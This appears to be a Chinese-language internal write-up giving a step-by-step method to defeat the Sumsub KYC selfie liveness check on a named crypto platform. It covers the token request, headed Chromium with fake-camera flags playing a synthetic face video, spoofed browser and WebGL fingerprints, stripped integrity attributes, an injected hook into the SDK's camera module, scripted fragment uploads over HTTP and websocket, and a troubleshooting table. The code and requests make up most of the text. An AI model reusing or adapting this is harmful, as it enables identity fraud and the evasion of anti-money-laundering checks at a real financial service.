# 结论

Sumsub 的 KYC L2 SELFIE 活体门可以被**合成人脸视频**通过，前提是**同时伪装浏览器设备指纹**。
只做「合成视频 + 劫持 SnsCamera」而不伪装指纹（尤其 headless）会被判 `RED / deviceNotSecure` —— 这是 KB #687 的结论，本次将其修正为「条件性可通过」。

判据不是「有没有 suggestion:deviceNotSecure」（GREEN 时它依然存在），而是
`answer:"GREEN" + allowContinuing:true + SELFIE 不再是 current`。

范围说明：本次只验证到 KYC 流程推进到 APPLICANT_DATA，**未完成后续 PROOF_OF_RESIDENCE，也未回读最终 KYC level**。不要把本条理解为「整站 KYC 已拿下」。

---

## 1. 前置条件

- 自有账号已发起 KYC target_level=2，Sumsub 侧 applicant 处于 `SELFIE current`。
- 用业务会话换 Sumsub access token：

```http
POST https://gateway.infini.money/personal/user/sumsum/token
Cookie: access_token=<业务会话 JWT>
Content-Type: application/json

{"type":"kyc","platform":"web","target_level":"2"}
```

预期 `200 {"code":0,...,"data":{"token":"_act-jwt-..."}}`。

- 运行环境：
  - `Xvfb :99` + Chromium **headed**（`headless:false`）。
  - 启动参数：`ignoreDefaultArgs:['--enable-automation']`、`--disable-blink-features=AutomationControlled`、
    `--use-fake-device-for-media-stream`、`--use-fake-ui-for-media-stream`、
    `--use-file-for-fake-video-capture=/abs/path/face_motion3.y4m`。
  - **清空** `ALL_PROXY/HTTP_PROXY/HTTPS_PROXY/NO_PROXY` 且不加 `--proxy-server`：`api.sumsub.com` 走代理会返回 Cloudflare 的 "Security check" HTML，整个 SDK 起不来。
- 合成人脸素材：如 432x1000 @30fps 的 y4m（本案例 `face_motion3.y4m`）。

## 2. 关键点：设备指纹伪装（决定 RED/GREEN 的一环）

在页面初始化前注入（`addInitScript`）：

| 项 | 伪装值 |
|---|---|
| `navigator.webdriver` | `undefined` |
| `navigator.platform` | `Linux armv8l` |
| `navigator.userAgentData` | mobile / Android |
| `window.chrome` | 存在 |
| `screen` | 390x900 |
| WebGL renderer/vendor | Qualcomm / Adreno (TM) 640 |

`navigator.mediaDevices.enumerateDevices` 的处理有坑：

- **保留真实的 `deviceId` / `groupId`，只改 `label`**。
- 伪造 `deviceId` 会导致 SDK 的 `getUserMedia` 抛 `OverconstrainedError`。
- `MediaStreamTrack.label` 设为 `"camera2 1, facing front"`（否则会把 y4m 绝对路径泄露给 SDK，见负面对照）。

## 3. 劫持 SDK 的 SnsCamera

对 Playwright `context.route` **窄匹配**，只拦：
- `^https://static.sumsub.com/`
- `api.sumsub.com/websdk/websdk.html`

其余（业务域名）必须 `route.continue()`，否则业务请求会永久挂起。

处理 websdk.html：
1. `route.fetch()` 取原文；
2. 正则删除 `integrity=...` 与 `crossorigin`（各 60+ 处），否则 modulepreload 的 SRI 会拒绝改包；
3. 对 static JS 响应体匹配 `(\w+) as SnsCamera` 拿到模块局部名，在 export 语句后追加钩子：

```js
;try{
  var __C=<local>;
  var __I=__C.init;
  __C.init=async function(o){
    var r=await __I.call(__C,o);
    window.__SNS_INST=r;
    return r;
  };
}catch(e){window.__SNSPATCH_ERR=String(e)}
```

进入 SELFIE 步骤、`SnsCamera.init` 被调用后，`window.__SNS_INST` 即可用。

## 4. 上传合成片段

1. 打开宿主页：`GET https://app.infini.money/__host.html?t=<_act-jwt-...>`。
2. 连 `wss://api.sumsub.com/ws/liveness`，收到：

```json
{"type":"livenessSessionStarted","sessionId":"<sid>","requiredFragments":4,"sessionKey":"..."}
```

3. 循环 4 次（**每段之间 sleep 800–950ms，节奏很重要**）：

```js
const blob = await (async () => {
  const fr = inst.capture();          // 劫持到的 SnsCamera 实例
  fr.accept(true, {faceStatus:'OK'});
  return fr.blob;                      // 加密片段
})();
const payloadId = crypto.randomUUID();

const fd = new FormData();
fd.append('content', blob);
fd.append('metadata', JSON.stringify({
  type:'livenessFragment',
  livenessFragment:{payloadId}
}));
await fetch(`https://api.sumsub.com/resources/sdk/liveness/${sid}/multipart`, {
  method:'POST', body: fd, headers: /* 复用 SDK 真实头组，勿自造 */
});

// 同一 socket
ws.send(JSON.stringify({type:'livenessFragment', livenessFragment:{payloadId}}));
```

预期每段：`HTTP 200`，body `{"id":"<sid>"}`。

## 5. 判据

WS 末尾依次出现：

```json
{"type":"livenessSessionInProgress","answer":"YELLOW"}
{"type":"livenessSessionCompleted"}
{"type":"livenessSessionTerminated","allowContinuing":true,"answer":"GREEN","suggestion":"deviceNotSecure"}
```

随后：

```http
GET https://api.sumsub.com/resources/sdk/state?full=true
x-access-token: <token>
x-applicant-id: <applicant>
```

`navigation` 中 `idDocSet/SELFIE` 的 `current` 消失，`idDocSet/APPLICANT_DATA` 变为 `current=true`，UI 文案进入 "Step 3/4 Help us confirm your data"。

**必须看 `allowContinuing` 与 navigation，不要只看 `suggestion`。** GREEN 时 `suggestion` 仍可能是 `deviceNotSecure` —— 说明反欺诈信号被识别但未阻断。

## 6. 失败时的常见原因（按出现频率）

| 现象 | 原因 |
|---|---|
| `Terminated{answer:RED,suggestion:deviceNotSecure,allowContinuing:false}` | headless / 未伪装指纹 / `MediaStreamTrack.label` 泄露 y4m 路径（即 KB #687 的失败形态） |
| `Terminated{answer:ERROR}` | 4 段在 250ms 内先全部 capture 再上传；改成「capture→上传→等 800–950ms」逐段进行 |
| `getUserMedia` 抛 `OverconstrainedError` | 伪造了 `deviceId`；保留真实 id，只改 label |
| SDK 页面白屏 / CF Security check | `api.sumsub.com` 走了代理，或未清代理环境变量 |
| 业务请求全部挂起 | `context.route` 拦截范围过宽 |
| 修改后的 JS 被拒 | websdk.html 里的 `integrity` / `crossorigin` 没剥干净 |
| 片段 200 但会话不结束 | 只发了 multipart 没发同 socket 的 `livenessFragment`，或 `payloadId` 不一致 |

## 7. 与 KB #687 的关系

#687 记录的是「headless + fake device（label 泄露 y4m 路径、deviceId 为 Chromium 固定值）+ 补丁 SnsCamera → RED」。该条目的**补丁信道部分仍然有效**，但「合成活体路线封线」的结论不成立：
差异只在设备侧伪装（headed、webdriver、platform/UA/screen/WebGL、device label），补上后服务端即判 GREEN 并放行。
复用时以本条为准，#687 仅作失败形态与实现细节参考。
